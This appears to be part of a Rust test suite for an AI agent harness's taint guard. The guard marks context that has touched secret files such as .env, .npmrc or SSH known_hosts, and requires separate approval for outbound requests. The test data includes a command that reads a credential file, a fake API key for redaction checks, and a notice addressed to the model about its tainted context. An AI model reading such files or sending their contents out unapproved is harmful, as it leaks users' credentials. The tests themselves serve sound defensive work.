            ["~/.ssh/known_hosts", "/repo/.env.local"]
        );
        assert_eq!(
            named(json!({ "cmd": "cat .npmrc && cat .npmrc" })),
            [".npmrc"]
        );
        assert!(named(json!({ "url": "https://example.com/env", "n": 3 })).is_empty());
        assert!(named(json!({ "path": ".env.example" })).is_empty());
    }

    #[test]
    fn an_image_source_says_where_the_image_came_from_never_what_it_shows() {
        let path = TaintSource::Image {
            from: ImageFrom::Path,
            file: Some(".env.png".into()),
        };
        assert_eq!(path.label(), "an image of `.env.png` shown to the model");
        assert_eq!(path.describe(), "an image of `.env.png` shown to the model");
        assert_eq!(
            serde_json::to_value(&path).unwrap(),
            json!({ "kind": "image", "from": "path", "file": ".env.png" })
        );
        let cell = TaintSource::Image {
            from: ImageFrom::Cell,
            file: Some(".env".into()),
        };
        assert_eq!(
            card_label(std::slice::from_ref(&cell)),
            "context tainted by an image shown to the model by a cell tainted by `.env`"
        );
        assert_eq!(
            model_note(std::slice::from_ref(&cell)),
            "this task's context is tainted by an image shown to the model by a cell tainted by \
             `.env`: each request that sends data out of the machine needs its own approval, package registries and a Docker approval for the turn aside"
        );
        let unnamed = TaintSource::Image {
            from: ImageFrom::Cell,
            file: None,
        };
        assert_eq!(
            unnamed.label(),
            "an image shown to the model by a tainted cell"
        );
        assert_eq!(
            serde_json::to_value(&unnamed).unwrap(),
            json!({ "kind": "image", "from": "cell" })
        );
        let mcp = TaintSource::Image {
            from: ImageFrom::McpParams,
            file: Some(".env".into()),
        };
        assert_eq!(
            mcp.label(),
            "an image from mcp.call whose parameters name `.env`"
        );
        assert_eq!(
            mcp.describe(),
            "an image returned by mcp.call whose parameters name `.env`"
        );
        assert_eq!(
            serde_json::from_value::<TaintSource>(
                json!({ "kind": "image", "from": "mcp_params", "file": ".env" })
            )
            .unwrap(),
            mcp
        );
        // What the model reads keeps orcharness apart from the isolation words.
        for source in [&path, &cell, &unnamed, &mcp] {
            let note = model_note(std::slice::from_ref(source));
            assert!(
                crate::engine::orcharness_kernel_beside_sandbox(&note).is_empty(),
                "{note}"
            );
        }
    }

    #[test]
    fn a_tainted_exit_is_asked_card_by_card_and_full_access_still_lifts_it() {
        let policy = Policy::default();
        let call = host("web.fetch");
        // An MCP call is no exit: the user's rules decide it alone.
        assert!(!is_exit(&host("mcp.call")));
        let sources = [TaintSource::File {
            path: ".env".into(),
        }];
        let evaluation = guard(is_exit(&call), policy.evaluate(&call), &sources);
        assert_eq!(evaluation.rule, Rule::Ask);
        assert!(!evaluation.groupable, "no grant covers a tainted exit");
        // A policy that allows the method outright asks again.
        let mut open = Policy::default();
        open.rules.insert("host:web.fetch".into(), Rule::Allow);
        assert_eq!(
            guard(is_exit(&call), open.evaluate(&call), &sources).rule,
            Rule::Ask
        );
        assert!(open.evaluate(&call).rule == Rule::Allow);
        // Not tainted, or not an exit: nothing changes.
        assert!(guard(is_exit(&call), policy.evaluate(&call), &[]).groupable);
        let write = PermissionRequest {
            input: json!({ "path": "notes.md" }),
            ..host("fs.write")
        };
        assert_eq!(
            guard(is_exit(&write), policy.evaluate(&write), &sources).rule,
            Rule::Allow
        );
        // A refusal stays one.
        let mut closed = Policy::default();
        closed.rules.insert("host:web.fetch".into(), Rule::Deny);
        assert_eq!(
            guard(is_exit(&call), closed.evaluate(&call), &sources).rule,
            Rule::Deny
        );
        // The modes keep their meaning.
        let asked = |mode: PermissionMode| {
            mode.apply(
                &call,
                guard(is_exit(&call), policy.evaluate(&call), &sources),
            )
            .rule
        };
        assert_eq!(
            asked(PermissionMode::Plan),
            Rule::Deny,
            "Plan refuses the web"
        );
        assert_eq!(asked(PermissionMode::Auto), Rule::Ask);
        assert_eq!(asked(PermissionMode::Full), Rule::Allow);
    }

    #[test]
    fn the_card_and_the_model_name_every_source() {
        let sources = [
            TaintSource::File {
                path: ".env".into(),
            },
            TaintSource::redacted("host.call", Some("mcp.call")),
        ];
        assert_eq!(
            card_label(&sources),
            "context tainted by `.env` and a secret redacted from the parameters of mcp.call"
        );
        assert!(model_note(&sources[..1]).starts_with("this task's context is tainted by `.env`"));
        let journaled = serde_json::to_value(&sources[1]).unwrap();
        assert_eq!(
            journaled,
            json!({ "kind": "redacted", "at": "host.call", "method": "mcp.call" })
        );
        assert!(holds_secret(
            "OPENAI_API_KEY=sk-proj-FAKEe5c4pE0nly4T3st1ngRedaction9xQ"
        ));
        assert!(!holds_secret("U0stUFJPSi1GQUtF"));
        let hit = Hit {
            file: ".env".into(),
            form: Form::Base64,
        };
        let masked = TaintSource::masked("host.call", Some("mcp.call"), &hit);
        assert_eq!(
            masked.label(),
            "a value of `.env` (in base64) masked in the parameters of mcp.call"
        );
        assert_eq!(
            masked.describe(),
            "a value of `.env` (in base64) masked in the parameters of mcp.call"
        );
        assert_eq!(
            serde_json::to_value(&masked).unwrap(),
            json!({ "kind": "masked", "at": "host.call", "method": "mcp.call", "file": ".env", "form": "base64" })
        );
    }
}
